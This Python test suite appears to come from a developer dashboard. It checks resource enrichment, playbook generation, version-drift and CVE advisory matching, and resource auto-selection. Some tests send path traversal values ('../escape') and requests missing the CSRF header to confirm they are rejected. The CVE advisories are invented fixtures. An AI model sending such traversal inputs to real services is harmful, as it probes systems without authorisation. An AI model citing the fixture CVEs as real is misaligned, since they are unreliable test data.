        enrich_mod = _load_script_module("enrich_registry_v4_deep", SF_ROOT / "scripts" / "enrich-registry.py")
        readme = (
            "# Kiss Translator\n\n"
            "A simple, open source bilingual translation browser extension and userscript for web pages and YouTube subtitles.\n\n"
            "## Features\n"
            "- Bilingual side-by-side translation for web articles and video subtitles\n"
            "- Supports custom dictionary rules and multiple translation APIs\n"
            "- Lightweight Chrome extension manifest v3 architecture\n\n"
            "```bash\n"
            "pnpm install && pnpm build\n"
            "```\n"
        )
        ds = enrich_mod.synthesize_deep_summary(
            resource={"id": "ref-kiss-translator", "name": "fishjar/kiss-translator", "type": "reference", "url": "https://github.com/fishjar/kiss-translator"},
            repo_metrics={"description": "Bilingual translation extension", "topics": ["chrome-extension", "translator", "subtitle"], "language": "TypeScript"},
            readme_text=readme,
            tree_paths=["src/background/index.ts", "src/content/index.ts", "src/ui/Dashboard.tsx", "package.json", "manifest.json"],
            pkg_json={"name": "kiss-translator"},
            projects_catalog=[
                {"name": "language-extension", "status": "active", "category": "learning", "tech": ["typescript", "chrome-extension", "plasmo"], "description": "OnlyDict bilingual dictionary extension"},
                {"name": "tg-bots", "status": "paused", "category": "automation", "tech": ["telegram-bot"], "description": "Telegram bots"},
            ],
        )
        self.assertIn("bilingual translation", ds["tldr"].lower())
        self.assertGreaterEqual(len(ds["key_capabilities"]), 2)
        self.assertEqual(ds["code_footprint"]["files_count"], 5)
        self.assertIn("pnpm install", ds["how_to_apply"]["quick_start_cmd"])
        self.assertTrue(any(p["project"] == "language-extension" for p in ds["applicable_projects"]))

        # Test Apply Gate API: future project playbook + current project Planning Chat + path traversal rejection
        reg_path = self.tmp_root / "shared" / "resource-registry" / "registry.json"
        reg = json.loads(reg_path.read_text(encoding="utf-8"))
        reg["resources"].append({
            "id": "ref-kiss-translator",
            "type": "reference",
            "leverage_tier": "high_leverage",
            "url": "https://github.com/fishjar/kiss-translator",
            "name": "fishjar/kiss-translator",
            "verdict": "effective",
            "deep_summary": ds,
        })
        reg_path.write_text(json.dumps(reg), encoding="utf-8")

        # Create a real project directory + factory.yaml inside tmp_root for apply test
        proj_dir = self.tmp_root / "projects" / "learning" / "language-extension"
        proj_dir.mkdir(parents=True, exist_ok=True)
        (self.tmp_root / "factory.yaml").write_text(
            "projects:\n"
            "  language-extension:\n"
            "    path: projects/learning/language-extension\n"
            "    status: active\n",
            encoding="utf-8",
        )
        rt = ControlPlaneRuntime(sf_root=self.tmp_root, storage_guard=self.guard, db=self.db, use_sandbox=False)
        try:
            rt.ensure_initialized()
            with mock.patch.object(dash_server, "SF_ROOT", self.tmp_root), mock.patch.object(dash_server, "REGISTRY_PATH", reg_path):
                # 1) Path traversal rejected
                bad = dash_server.api_resource_apply(rt, {
                    "resource_id": "ref-kiss-translator",
                    "target_project": "../escape",
                    "apply_mode": "adopt_pattern",
                })
                self.assertFalse(bad["ok"])

                # 2) Future project -> saves Apply Playbook in knowledge-base/patterns/apply-playbooks/
                fut = dash_server.api_resource_apply(rt, {
                    "resource_id": "ref-kiss-translator",
                    "target_project": "__future__",
                    "apply_mode": "adopt_pattern",
                    "custom_goal": "Học cơ chế dịch phụ đề song ngữ cho app học ngôn ngữ",
                    "action": "save_playbook",
                })
                self.assertTrue(fut["ok"], fut)
                self.assertTrue((self.tmp_root / fut["playbook_path"]).is_file())
                self.assertIsNone(fut["conversation_id"])

                # 3) Current project -> saves Playbook inside project-os/applied-resources/ AND opens Planning Chat!
                cur = dash_server.api_resource_apply(rt, {
                    "resource_id": "ref-kiss-translator",
                    "target_project": "language-extension",
                    "apply_mode": "adopt_pattern",
                    "custom_goal": "Tích hợp dịch phụ đề YouTube sạch vào OnlyDict",
                    "action": "open_agent_chat",
                })
                self.assertTrue(cur["ok"], cur)
                self.assertIn("project-os/applied-resources/", cur["playbook_path"])
                self.assertTrue((self.tmp_root / cur["playbook_path"]).is_file())
                self.assertTrue(cur["conversation_id"])
                self.assertTrue(cur["conversation_url"].startswith("/agent-chat/"))

                # Verify conversation is seeded with system playbook only (no fake human turn) & applied_gates recorded
                conv_detail = rt.chat.get_conversation_detail(cur["conversation_id"])
                self.assertIsNotNone(conv_detail)
                apply_msgs = conv_detail.get("messages") or []
                self.assertEqual(len(apply_msgs), 1)
                self.assertEqual(apply_msgs[0]["sender"], "system")
                self.assertEqual(apply_msgs[0]["metadata"].get("kind"), "resource_apply_playbook")
                self.assertEqual(apply_msgs[0]["metadata"].get("kickoff_prompt"), cur["apply_prompt"])
                self.assertFalse(cur.get("reused_conversation"))
                cur_again = dash_server.api_resource_apply(rt, {
                    "resource_id": "ref-kiss-translator",
                    "target_project": "language-extension",
                    "apply_mode": "adopt_pattern",
                    "custom_goal": "Tích hợp dịch phụ đề YouTube sạch vào OnlyDict",
                    "action": "open_agent_chat",
                })
                self.assertTrue(cur_again["ok"], cur_again)
                self.assertEqual(cur_again["conversation_id"], cur["conversation_id"])
                self.assertTrue(cur_again.get("reused_conversation"))
                updated_reg = json.loads(reg_path.read_text(encoding="utf-8"))
                rec = next(r for r in updated_reg["resources"] if r["id"] == "ref-kiss-translator")
                self.assertEqual(len(rec.get("applied_gates") or []), 2)
        finally:
            rt.shutdown()

    def test_12_resource_drift_and_cve_matching(self) -> None:
        import resource_drift as rd

        # Semver parsing handles ranges, bare majors, scoped tags, and rejects non-version prose
        self.assertEqual(rd.parse_semver_tuple("^4.7.0"), (4, 7, 0))
        self.assertEqual(rd.parse_semver_tuple("^4"), (4, 0, 0))
        self.assertEqual(rd.parse_semver_tuple("v5.0.1"), (5, 0, 1))
        self.assertEqual(rd.parse_semver_tuple("@cloudflare/vite-plugin@1.72.2"), (1, 72, 2))
        self.assertIsNone(rd.parse_semver_tuple("configured"))
        self.assertIsNone(rd.parse_semver_tuple("1 artifacts"))
        self.assertIsNone(rd.parse_semver_tuple("24 skills installed"))
        self.assertIsNone(rd.parse_semver_tuple("D1 binding"))

        # Worst-case drift across multiple projects ensures upgraded sibling never masks outdated projects
        self.assertEqual(
            rd.compute_version_drift(["^3.1.1", "^5.1.2"], "5.1.2"),
            "major_behind",
        )
        pdrifts = rd.compute_project_drifts(
            {"app-old": "^3.1.1", "app-mid": "^5.0.0", "app-new": "^5.1.2"},
            "5.1.2",
        )
        self.assertEqual([p["project"] for p in pdrifts], ["app-old", "app-mid"])
        self.assertEqual(pdrifts[0]["drift"], "major_behind")
        self.assertEqual(pdrifts[1]["drift"], "minor_behind")

        # Semver range matching for GitHub Security Advisories (comma-separated, space-separated, hyphen & OR)
        self.assertTrue(rd.version_in_range("^3.1.1", ">= 3.0.0, < 3.2.4"))
        self.assertFalse(rd.version_in_range("^5.1.2", ">= 3.0.0, < 3.2.4"))
        self.assertTrue(rd.version_in_range("^15.3.3", ">= 10.0.0  <= 15.5.27"))
        self.assertFalse(rd.version_in_range("^15.5.29", ">= 10.0.0  <= 15.5.27"))
        self.assertTrue(rd.version_in_range("^4.50.0", ">=2.0.15, 3.0.0 - 3.114.16, 4.0.0 - 4.59.0"))
        self.assertFalse(rd.version_in_range("^4.92.0", ">=2.0.15, 3.0.0 - 3.114.16, 4.0.0 - 4.59.0"))
        self.assertTrue(rd.version_in_range("^3.100.0", ">=2.0.15, 3.0.0 - 3.114.16, 4.0.0 - 4.59.0"))
        self.assertTrue(rd.version_in_range("1.5.0", "< 1.6.0 || >= 2.0.0, < 2.1.0"))
        self.assertFalse(rd.version_in_range("2.1.0", "< 1.6.0 || >= 2.0.0, < 2.1.0"))

        raw_advs = rd.normalize_github_advisories([
            {
                "ghsa_id": "GHSA-test-crit",
                "cve_id": "CVE-2026-0001",
                "severity": "critical",
                "state": "published",
                "summary": "RCE in old Vitest",
                "html_url": "https://github.com/vitest-dev/vitest/security/advisories/GHSA-test-crit",
                "published_at": "2026-02-01T00:00:00Z",
                "vulnerabilities": [{
                    "package": {"ecosystem": "npm", "name": "vitest"},
                    "vulnerable_version_range": "< 3.2.4",
                    "first_patched_version": "3.2.4",
                }],
            },
        ])
        # Unused repo -> 0 applicable advisories
        ev_unused = rd.evaluate_advisories(raw_advs, package_names=["vitest"], project_versions={})
        self.assertEqual(ev_unused["security_advisories_count"], 0)
        self.assertEqual(ev_unused["highest_cve_severity"], "none")
        self.assertEqual(ev_unused["repo_advisories_count"], 1)

        # Already patched -> 0 applicable advisories
        ev_patched = rd.evaluate_advisories(raw_advs, package_names=["vitest"], project_versions={"app-new": "^5.1.2"})
        self.assertEqual(ev_patched["security_advisories_count"], 0)
        self.assertEqual(ev_patched["highest_cve_severity"], "none")

        # Mixed projects -> only vulnerable project flagged
        ev_mixed = rd.evaluate_advisories(
            raw_advs,
            package_names=["vitest"],
            project_versions={"app-old": "^3.1.1", "app-new": "^5.1.2"},
        )
        self.assertEqual(ev_mixed["security_advisories_count"], 1)
        self.assertEqual(ev_mixed["highest_cve_severity"], "critical")
        self.assertEqual(
            [p["project"] for p in ev_mixed["applicable_advisories"][0]["affected_projects"]],
            ["app-old"],
        )

        # Enrichable detection skips non-GitHub/npm/PyPI doc links like cloudflare-d1
        self.assertFalse(rd.is_enrichable_resource({"id": "cloudflare-d1", "url": "https://developers.cloudflare.com/d1/"}))
        self.assertTrue(rd.is_enrichable_resource({"id": "hono", "url": "https://github.com/honojs/hono"}))

        # Stale full-enrich detector is immune to polluted last_enriched from 0-target --only-missing runs
        stale_reg = {
            "last_enriched": datetime.now().strftime("%Y-%m-%d %H:%M"),
            "resources": [
                {
                    "id": "hono-framework",
                    "url": "https://github.com/honojs/hono",
                    "auto_metrics": {"fetched_at": "2026-01-01 10:00", "auto_score": 9.0, "data": {}},
                },
                {
                    "id": "cloudflare-d1",
                    "url": "https://developers.cloudflare.com/d1/",
                    "auto_metrics": {"fetched_at": None, "auto_score": None, "data": {}},
                },
            ],
        }
        self.assertTrue(dash_server._is_full_enrich_stale(stale_reg, max_age_hours=6))
        fresh_reg = {**stale_reg, "last_full_enriched": datetime.now().strftime("%Y-%m-%d %H:%M")}
        self.assertFalse(dash_server._is_full_enrich_stale(fresh_reg, max_age_hours=6))

    def test_13_scanner_primary_package_and_instant_drift_recompute(self) -> None:
        import resource_drift as rd

        scan_mod = _load_script_module("scan_resources_drift_test", SF_ROOT / "scripts" / "scan-resources.py")
        proj_dir = self.tmp_root / "projects" / "web" / "demo-app"
        proj_dir.mkdir(parents=True, exist_ok=True)
        # Put auxiliary plugin BEFORE canonical tailwindcss, and config files alongside real semver package.json
        (proj_dir / "package.json").write_text(
            json.dumps({
                "dependencies": {
                    "@tailwindcss/typography": "^0.5.16",
                    "tailwindcss": "^4.1.8",
                    "hono": "^4.7.0",
                },
                "devDependencies": {
                    "wrangler": "^4.10.0",
                    "turbo": "^2.5.0",
                },
            }),
            encoding="utf-8",
        )
        (proj_dir / "wrangler.toml").write_text("name = 'demo'\n", encoding="utf-8")
        (proj_dir / "turbo.json").write_text('{"tasks": {}}\n', encoding="utf-8")
        # Nested third-party cloned repo must NOT leak upstream dependencies into local project drift
        clone_dir = proj_dir / "upstream-clone"
        (clone_dir / ".git").mkdir(parents=True, exist_ok=True)
        (clone_dir / ".git" / "config").write_text(
            '[remote "origin"]\n\turl = https://github.com/example-org/upstream-tool.git\n',
            encoding="utf-8",
        )
        (clone_dir / "package.json").write_text(
            json.dumps({"devDependencies": {"@biomejs/biome": "^1.0.0", "vitest": "^1.0.0"}}),
            encoding="utf-8",
        )

        scanned = scan_mod.scan_project_non_library(proj_dir, quick=True)
        det = scanned["detected"]
        self.assertEqual(det["tailwindcss"]["version"], "^4.1.8")
        self.assertEqual(det["wrangler"]["version"], "^4.10.0")
        self.assertEqual(det["turborepo"]["version"], "^2.5.0")
        self.assertNotIn("biomejs", det)
        self.assertNotIn("vitest", det)

        # Instant drift recompute when project upgrades from 4.7.0 -> 5.0.1
        res = {
            "id": "hono-framework",
            "package_ref": {"npm": "hono"},
            "auto_experience": {"versions_used": ["^4.7.0"], "project_versions": {"demo-app": "^4.7.0"}},
            "auto_metrics": {"data": {"npm_latest_version": "5.0.1", "version_drift": "unknown"}},
        }
        rd.recompute_resource_drift(res)
        self.assertEqual(res["auto_metrics"]["data"]["version_drift"], "major_behind")
        self.assertEqual(len(res["auto_metrics"]["data"]["project_drifts"]), 1)

        res["auto_experience"] = {"versions_used": ["^5.0.1"], "project_versions": {"demo-app": "^5.0.1"}}
        rd.recompute_resource_drift(res)
        self.assertEqual(res["auto_metrics"]["data"]["version_drift"], "up_to_date")
        self.assertEqual(res["auto_metrics"]["data"]["project_drifts"], [])

    def test_14_drift_findings_sync_auto_resolve_and_remediate_api(self) -> None:
        import resource_drift as rd

        for slug in ("feedcontrolbot", "onlydict"):
            (self.tmp_root / "projects" / "apps" / slug).mkdir(parents=True, exist_ok=True)
        (self.tmp_root / "factory.yaml").write_text(
            "projects:\n"
            "  feedcontrolbot:\n"
            "    path: projects/apps/feedcontrolbot\n"
            "    status: active\n"
            "  onlydict:\n"
            "    path: projects/apps/onlydict\n"
            "    status: active\n",
            encoding="utf-8",
        )

        reg_path = self.tmp_root / "shared" / "resource-registry" / "registry.json"
        adv_vitest = rd.normalize_github_advisories([{
            "ghsa_id": "GHSA-vitest-crit",
            "cve_id": "CVE-2026-9999",
            "severity": "critical",
            "state": "published",
            "summary": "Critical arbitrary code execution in Vitest < 3.2.4",
            "html_url": "https://github.com/vitest-dev/vitest/security/advisories/GHSA-vitest-crit",
            "published_at": "2026-03-10T00:00:00Z",
            "vulnerabilities": [{
                "package": {"ecosystem": "npm", "name": "vitest"},
                "vulnerable_version_range": "< 3.2.4",
                "first_patched_version": "3.2.4",
            }],
        }])
        hono_r = {
            "id": "hono-framework",
            "name": "Hono — Web Framework",
            "type": "framework",
            "leverage_tier": "baseline",
            "url": "https://github.com/honojs/hono",
            "package_ref": {"npm": "hono"},
            "auto_experience": {
                "projects_list": ["feedcontrolbot"],
                "versions_used": ["^4.7.0"],
                "project_versions": {"feedcontrolbot": "^4.7.0"},
            },
            "auto_metrics": {
                "fetched_at": "2026-12-14 21:00",
                "auto_score": 9.2,
                "data": {"npm_latest_version": "5.0.1", "latest_release_tag": "v5.0.1", "security_advisories": []},
            },
        }
        vitest_r = {
            "id": "vitest",
            "name": "Vitest",
            "type": "tool",
            "leverage_tier": "baseline",
            "url": "https://github.com/vitest-dev/vitest",
            "package_ref": {"npm": "vitest"},
            "auto_experience": {
                "projects_list": ["onlydict", "feedcontrolbot"],
                "versions_used": ["^3.1.1", "^5.1.2"],
                "project_versions": {"onlydict": "^3.1.1", "feedcontrolbot": "^5.1.2"},
            },
            "auto_metrics": {
                "fetched_at": "2026-12-14 21:00",
                "auto_score": 9.0,
                "data": {
                    "npm_latest_version": "5.1.2",
                    "latest_release_tag": "v5.1.2",
                    "security_advisories": adv_vitest,
                },
            },
        }
        unused_r = {
            "id": "cloakbrowser",
            "name": "CloakBrowser",
            "type": "tool",
            "leverage_tier": "high_leverage",
            "url": "https://github.com/CloakHQ/CloakBrowser",
            "auto_experience": {},
            "auto_metrics": {
                "fetched_at": "2026-12-14 21:00",
                "auto_score": 8.0,
                "data": {"security_advisories": adv_vitest},
            },
        }
        for item in (hono_r, vitest_r, unused_r):
            rd.recompute_resource_drift(item)
        reg_path.write_text(json.dumps({"resources": [hono_r, vitest_r, unused_r], "trials": []}), encoding="utf-8")

        rt = ControlPlaneRuntime(sf_root=self.tmp_root, storage_guard=self.guard, db=self.db, use_sandbox=False)
        secret = "drift_api_secret"
        token = dash_server._make_session_token(secret)
        auth_headers = {
            "Host": "127.0.0.1:3456",
            "Origin": "http://127.0.0.1:3456",
            "Cookie": f"{dash_server.SESSION_COOKIE_NAME}={token}",
            "X-SF-Requested-With": "SoftwareFactory",
            "Content-Type": "application/json",
        }
        no_csrf = {k: v for k, v in auth_headers.items() if k != "X-SF-Requested-With"}

        class _TestHandler(dash_server.DashboardHandler):
            _control_plane_override = rt

        try:
            rt.ensure_initialized()
            with (
                mock.patch.object(dash_server, "SF_ROOT", self.tmp_root),
                mock.patch.object(dash_server, "REGISTRY_PATH", reg_path),
                mock.patch.object(dash_server, "_load_auth_config", return_value=("pw", secret)),
            ):
                # 1) Single-resource lookup works even for hidden baseline item
                st_item, _, raw_item = _dispatch_handler(_TestHandler, "GET", "/api/resources?id=hono-framework", headers=auth_headers)
                self.assertEqual(st_item, 200)
                b_item = json.loads(raw_item)
                self.assertTrue(b_item["ok"])
                self.assertEqual(b_item["resource"]["id"], "hono-framework")

                # 2) Sync findings creates deduplicated findings for affected projects (and 0 for unused cloakbrowser)
                sync1 = dash_server.sync_resource_drift_findings(rt, trigger_source="schedule")
                self.assertTrue(sync1["ok"])
                # hono version_drift(feedcontrolbot) + vitest security_advisory(onlydict) + vitest version_drift(onlydict) = 3
                self.assertEqual(sync1["created"], 3)
                self.assertEqual(sync1["resolved"], 0)

                # Re-sync deduplicates without creating duplicates
                sync2 = dash_server.sync_resource_drift_findings(rt, trigger_source="schedule")
                self.assertEqual(sync2["created"], 0)
                self.assertEqual(sync2["deduplicated"], 3)

                # 3) Upgrade feedcontrolbot hono -> auto-resolves feedcontrolbot's drift finding!
                hono_r["auto_experience"] = {
                    "projects_list": ["feedcontrolbot"],
                    "versions_used": ["^5.0.1"],
                    "project_versions": {"feedcontrolbot": "^5.0.1"},
                }
                rd.recompute_resource_drift(hono_r)
                reg_path.write_text(json.dumps({"resources": [hono_r, vitest_r, unused_r], "trials": []}), encoding="utf-8")
                sync3 = dash_server.sync_resource_drift_findings(rt, trigger_source="event")
                self.assertEqual(sync3["resolved"], 1)
                self.assertEqual(sync3["open_synced"], 2)

                # 4) Remediation POST route rejects missing CSRF (403) and path traversal (400)
                st_nocsrf, _, _ = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/drift/remediate",
                    headers=no_csrf,
                    body=json.dumps({"resource_id": "vitest", "target_project": "onlydict"}).encode(),
                )
                self.assertEqual(st_nocsrf, 403)

                st_bad, _, _ = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/drift/remediate",
                    headers=auth_headers,
                    body=json.dumps({"resource_id": "vitest", "target_project": "../escape"}).encode(),
                )
                self.assertEqual(st_bad, 400)

                # 5) Valid remediation generates CVE playbook + opens Planning Chat + records drift_remediations
                st_rem, _, raw_rem = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/drift/remediate",
                    headers=auth_headers,
                    body=json.dumps({
                        "resource_id": "vitest",
                        "kind": "security_advisory",
                        "target_project": "onlydict",
                        "action": "open_agent_chat",
                    }).encode(),
                )
                self.assertEqual(st_rem, 200, raw_rem)
                b_rem = json.loads(raw_rem)
                self.assertTrue(b_rem["ok"])
                self.assertEqual(b_rem["current_version"], "^3.1.1")
                self.assertEqual(b_rem["target_version"], "5.1.2")
                pb_path = self.tmp_root / b_rem["playbook_path"]
                self.assertTrue(pb_path.is_file())
                pb_txt = pb_path.read_text(encoding="utf-8")
                self.assertIn("CVE-2026-9999", pb_txt)
                self.assertIn("3.2.4", pb_txt)
                self.assertTrue(b_rem["conversation_id"])
                self.assertFalse(b_rem.get("reused_conversation"))
                conv = rt.chat.get_conversation_detail(b_rem["conversation_id"])
                self.assertIsNotNone(conv)
                rem_msgs = conv.get("messages") or []
                self.assertEqual(len(rem_msgs), 1)
                self.assertEqual(rem_msgs[0]["sender"], "system")
                self.assertEqual(rem_msgs[0]["metadata"].get("kind"), "resource_drift_playbook")
                self.assertEqual(rem_msgs[0]["metadata"].get("kickoff_prompt"), b_rem["remediation_prompt"])

                # Re-submitting identical unstarted remediation reuses the same conversation without duplicating history
                st_rem2, _, raw_rem2 = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/drift/remediate",
                    headers=auth_headers,
                    body=json.dumps({
                        "resource_id": "vitest",
                        "kind": "security_advisory",
                        "target_project": "onlydict",
                        "action": "open_agent_chat",
                    }).encode(),
                )
                self.assertEqual(st_rem2, 200, raw_rem2)
                b_rem2 = json.loads(raw_rem2)
                self.assertEqual(b_rem2["conversation_id"], b_rem["conversation_id"])
                self.assertTrue(b_rem2.get("reused_conversation"))
                reg_after_rem = json.loads(reg_path.read_text(encoding="utf-8"))
                vitest_after = next(r for r in reg_after_rem["resources"] if r["id"] == "vitest")
                self.assertEqual(len(vitest_after.get("drift_remediations") or []), 1)

                # 6) /api/resources/drift/sync route works
                st_ds, _, raw_ds = _dispatch_handler(
                    _TestHandler,
                    "POST",
                    "/api/resources/drift/sync",
                    headers=auth_headers,
                    body=b"{}",
                )
                self.assertEqual(st_ds, 200)
                self.assertTrue(json.loads(raw_ds)["ok"])

                # 7) /api/resources/drift/check route works (mocking scan/enrich subprocesses)
                with (
                    mock.patch.object(dash_server, "api_rescan", return_value={"ok": True, "scan_info": {"projects_scanned": 2}}),
                    mock.patch.object(dash_server, "api_enrich", return_value={"ok": True, "last_enriched": "2026-12-14 22:00"}),
                ):
                    st_chk, _, raw_chk = _dispatch_handler(
                        _TestHandler,
                        "POST",
                        "/api/resources/drift/check",
                        headers=auth_headers,
                        body=json.dumps({"rescan": True, "enrich": True}).encode(),
                    )
                    self.assertEqual(st_chk, 200, raw_chk)
                    b_chk = json.loads(raw_chk)
                    self.assertTrue(b_chk["ok"])
                    self.assertIn("drift_alerts", b_chk)
                    self.assertTrue(b_chk["sync"]["ok"])
        finally:
            rt.shutdown()

    def test_14b_auto_watcher_detects_nested_monorepo_manifests_and_startup_stale(self) -> None:
        nested = self.tmp_root / "projects" / "learning" / "mono-demo" / "app" / "apps" / "web"
        nested.mkdir(parents=True, exist_ok=True)
        nm = self.tmp_root / "projects" / "learning" / "mono-demo" / "node_modules" / "pkg"
        nm.mkdir(parents=True, exist_ok=True)
        (nm / "package.json").write_text('{"name":"ignored"}', encoding="utf-8")
        pkg = nested / "package.json"
        pkg.write_text('{"dependencies":{"next":"^16.5.1"}}', encoding="utf-8")
        os.utime(pkg, (1700000000, 1700000000))
        with mock.patch.object(dash_server, "SF_ROOT", self.tmp_root):
            fp1, mt1 = dash_server._compute_projects_fingerprint_with_mtime()
            self.assertIn("app/apps/web/package.json", fp1)
            self.assertNotIn("node_modules", fp1)
            os.utime(pkg, (1700001000, 1700001000))
            fp2, mt2 = dash_server._compute_projects_fingerprint_with_mtime()
            self.assertNotEqual(fp1, fp2)
            self.assertGreaterEqual(mt2, 1700001000)
        from datetime import datetime
        stale_date = datetime.fromtimestamp(1700000500).strftime("%Y-%m-%d %H:%M")
        fresh_date = datetime.fromtimestamp(1700001000).strftime("%Y-%m-%d %H:%M")
        self.assertTrue(dash_server._is_scan_stale_for_manifests({"last_scan": {"date": stale_date}}, 1700001000.0, now_ts=1700001100.0))
        self.assertFalse(dash_server._is_scan_stale_for_manifests({"last_scan": {"date": fresh_date}}, 1700001000.0, now_ts=1700001100.0))
        self.assertFalse(dash_server._is_scan_stale_for_manifests({"last_scan": {"date": stale_date}}, 1700009000.0, now_ts=1700001100.0))

    def test_15_enrich_only_missing_preserves_last_full_enriched(self) -> None:
        enrich_mod = _load_script_module("enrich_only_missing_test", SF_ROOT / "scripts" / "enrich-registry.py")
        reg_path = self.tmp_root / "shared" / "resource-registry" / "registry.json"
        reg_path.write_text(
            json.dumps({
                "last_enriched": "2026-12-12 11:02",
                "last_full_enriched": "2026-12-12 11:02",
                "resources": [
                    {
                        "id": "cloudflare-d1",
                        "name": "Cloudflare D1",
                        "url": "https://developers.cloudflare.com/d1/",
                        "auto_metrics": {"fetched_at": None, "data": {}, "auto_score": None},
                    },
                ],
                "trials": [],
            }),
            encoding="utf-8",
        )
        with (
            mock.patch.object(enrich_mod, "REGISTRY", reg_path),
            mock.patch.object(enrich_mod, "CACHE_PATH", self.tmp_root / "enrich-cache.json"),
            mock.patch.object(enrich_mod, "get_github_token", return_value=""),
            mock.patch.object(sys, "argv", ["enrich-registry.py", "--only-missing"]),
        ):
            enrich_mod.main()
        after = json.loads(reg_path.read_text(encoding="utf-8"))
        # Must NOT overwrite last_enriched / last_full_enriched when 0 enrichable targets ran!
        self.assertEqual(after["last_enriched"], "2026-12-12 11:02")
        self.assertEqual(after["last_full_enriched"], "2026-12-12 11:02")
        self.assertEqual(after["last_enrich_stats"]["targets"], 0)
        self.assertEqual(after["last_enrich_stats"]["mode"], "only_missing")

    def test_16_task_aware_ai_auto_selection_and_zero_manual_apply_ui(self) -> None:
        reg_path = self.tmp_root / "shared" / "resource-registry" / "registry.json"
        reg = json.loads(reg_path.read_text(encoding="utf-8"))
        reg["resources"].extend([
            {
                "id": "ref-kiss-translator",
                "type": "reference",
                "leverage_tier": "high_leverage",
                "url": "https://github.com/fishjar/kiss-translator",
                "name": "fishjar/kiss-translator",
                "description": "Bilingual subtitle and web page translation Chrome extension",
                "tags": ["subtitle", "translation", "chrome-extension", "dictionary"],
                "verdict": "effective",
                "deep_summary": {
                    "tldr": "Bilingual side-by-side translation for web articles and YouTube subtitles",
                    "how_to_apply": {"quick_start_cmd": "pnpm install && pnpm build"},
                    "applicable_projects": [{"project": "language-extension", "status": "active", "reason": "subtitle translation"}],
                },
            },
            {
                "id": "yt-dlp",
                "type": "cli",
                "leverage_tier": "high_leverage",
                "url": "https://github.com/yt-dlp/yt-dlp",
                "name": "yt-dlp",
                "description": "Feature-rich command-line video downloader supporting YouTube and media sites",
                "tags": ["video", "download", "youtube", "media"],
                "verdict": "essential",
                "install_method": "brew install yt-dlp",
            },
            {
                "id": "old-replaced-tool",
                "type": "tool",
                "leverage_tier": "high_leverage",
                "url": "https://github.com/old/replaced-tool",
                "name": "old-replaced-tool",
                "description": "Old subtitle translation tool",
                "tags": ["subtitle", "translation"],
                "verdict": "replaced",
                "replaced_by": "ref-kiss-translator",
            },
            {
                "id": "tailwindcss",
                "type": "framework",
                "leverage_tier": "baseline",
                "url": "https://github.com/tailwindlabs/tailwindcss",
                "name": "Tailwind CSS",
                "description": "Utility-first CSS framework",
                "tags": ["css", "subtitle"],
                "verdict": "essential",
            },
        ])
        reg_path.write_text(json.dumps(reg, ensure_ascii=False, indent=2), encoding="utf-8")

        rt = ControlPlaneRuntime(sf_root=self.tmp_root, storage_guard=self.guard, db=self.db, use_sandbox=False)
        try:
            rt.ensure_initialized()

            # 1) All AI orchestrators share resource_brief_provider wiring
            self.assertIsNotNone(rt.compiler.resource_brief_provider)
            self.assertIs(rt.review_runner.compiler, rt.compiler)
            self.assertIsNotNone(rt.fix_runner.resource_brief_provider)
            self.assertIsNotNone(rt.kaizen.compiler.resource_brief_provider)

            # 2) Vietnamese natural-language query auto-selects matching high-leverage resource & excludes replaced/baseline
            sel_sub = rt.scout.select_relevant_resources(
                project_slug="factory",
                query="thêm tính năng dịch phụ đề YouTube cho chrome extension",
            )
            picked_ids = [r["id"] for r in sel_sub["selected_resources"]]
            self.assertIn("ref-kiss-translator", picked_ids)
            self.assertNotIn("old-replaced-tool", picked_ids)
            self.assertNotIn("tailwindcss", picked_ids)
            self.assertTrue(sel_sub["query_active"])

            # 3) Unrelated chit-chat produces zero false-positive turn deltas
            empty_delta, empty_ids = rt.scout.build_turn_resource_delta(
                project_slug="factory",
                query="ok tiếp đi",
                already_injected_ids=set(),
            )
            self.assertEqual(empty_delta, "")
            self.assertEqual(empty_ids, [])

            # 4) Topic shift on native_resume turn 2+ emits compact delta and deduplicates on turn 3
            delta2, ids2 = rt.scout.build_turn_resource_delta(
                project_slug="factory",
                query="làm script tải video YouTube nhanh",
                already_injected_ids=set(),
                surface="chat_resume",
                record_attribution=True,
            )
            self.assertIn("yt-dlp", delta2)
            self.assertIn("yt-dlp", ids2)
            delta3, ids3 = rt.scout.build_turn_resource_delta(
                project_slug="factory",
                query="tải video YouTube tiếp",
                already_injected_ids=set(ids2),
                surface="chat_resume",
                record_attribution=True,
            )
            self.assertNotIn("yt-dlp", ids3)

            # 5) ContextCompiler passes custom_instructions as task query & records attribution
            compiled = rt.compiler.compile_context(
                project_dir=self.tmp_root,
                project_slug="factory",
                token_budget=4500,
                custom_instructions="Giúp tôi thiết kế cơ chế dịch phụ đề song ngữ cho extension",
            )
            self.assertIn("Auto-Selected Resources for This Task", compiled["prompt_context"])
            self.assertIn("ref-kiss-translator", compiled["prompt_context"])
            self.assertIn("AI_TOOLING_INDEX.md", compiled["prompt_context"])

            stats = rt.scout.get_auto_selection_stats()
            self.assertGreaterEqual(stats["total_count"], 2)
            self.assertIn("ref-kiss-translator", stats["by_resource"])
            self.assertIn("yt-dlp", stats["by_resource"])

            # 6) Compact AI_TOOLING_INDEX.md generated in runtime-docs/ for external IDE/CLI agents (never dirties Git repo)
            idx_path = rt.scout.sync_ai_tooling_index_markdown()
            self.assertEqual(idx_path, str(rt.scout.ai_index_md_path))
            self.assertFalse((self.tmp_root / "shared" / "resource-registry" / "AI_TOOLING_INDEX.md").exists())
            idx_txt = Path(idx_path).read_text(encoding="utf-8")
            self.assertIn("SoftwareFactory AI Auto-Tooling Index", idx_txt)
            self.assertIn("yt-dlp", idx_txt)
            self.assertIn("old-replaced-tool", idx_txt)
            self.assertNotIn("Tailwind CSS", idx_txt)

            # 7) API preview endpoint & /api/resources live auto_selection enrichment
            with mock.patch.object(dash_server, "SF_ROOT", self.tmp_root), mock.patch.object(dash_server, "REGISTRY_PATH", reg_path):
                prev = dash_server.api_resources_auto_select(rt, {
                    "query": "tải video youtube",
                    "project_slug": "factory",
                })
                self.assertTrue(prev["ok"])
                self.assertTrue(any(r["id"] == "yt-dlp" for r in prev["selection"]["selected_resources"]))

                res_payload = dash_server.api_resources({"significant": ["all"]}, cp=rt)
                self.assertGreaterEqual(res_payload["meta"]["auto_selections"]["total_count"], 2)
                yt_row = next(r for r in res_payload["resources"] if r["id"] == "yt-dlp")
                self.assertGreaterEqual(yt_row["auto_selection"]["count"], 1)

